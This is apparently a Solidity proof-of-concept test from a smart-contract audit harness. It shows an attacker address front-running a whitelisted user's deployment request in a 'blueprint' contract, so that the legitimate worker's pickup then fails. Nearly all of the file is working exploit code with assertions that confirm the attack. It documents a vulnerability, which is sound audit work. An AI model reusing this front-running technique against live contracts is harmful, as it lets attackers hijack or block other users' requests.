// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_446_L05_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim1 = address(0xBEEF);
    address victim2 = address(0xBEEF2);
    address worker = address(0xCAFE);
    address attacker = address(0xA77AC);

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim1);
        blueprint.addWhitelistAddress(victim2);
        nft.mint(victim1, 1);
        nft.mint(victim2, 2);
    }

    function _createWhitelistRequest(address user, bytes32 pid, uint256 tokenId) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithWhitelistUsers(pid, "proposal", address(0), "server", tokenId);
    }

    function _pickupData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(victim1);
        _victim(victim2);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();
        bytes32 pid1 = keccak256("p1");
        bytes32 pid2 = keccak256("p2");
        bytes32 req1 = _createWhitelistRequest(victim1, pid1, 1);
        bytes32 req2 = _createWhitelistRequest(victim2, pid2, 2);

        vm.prank(worker);
        bool okBefore = _probe("pickup", address(blueprint), _pickupData(pid1, req1));
        assertTrue(okBefore, "legit pickup before failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);
        (, address pickedBy) = blueprint.requestDeploymentStatus(req2);
        assertEq(pickedBy, attacker, "attacker did not pick up");

        vm.prank(worker);
        bool okAfter = _probe("pickup", address(blueprint), _pickupData(pid2, req2));
        assertFalse(okAfter, "legit pickup after succeeded");
    }
}
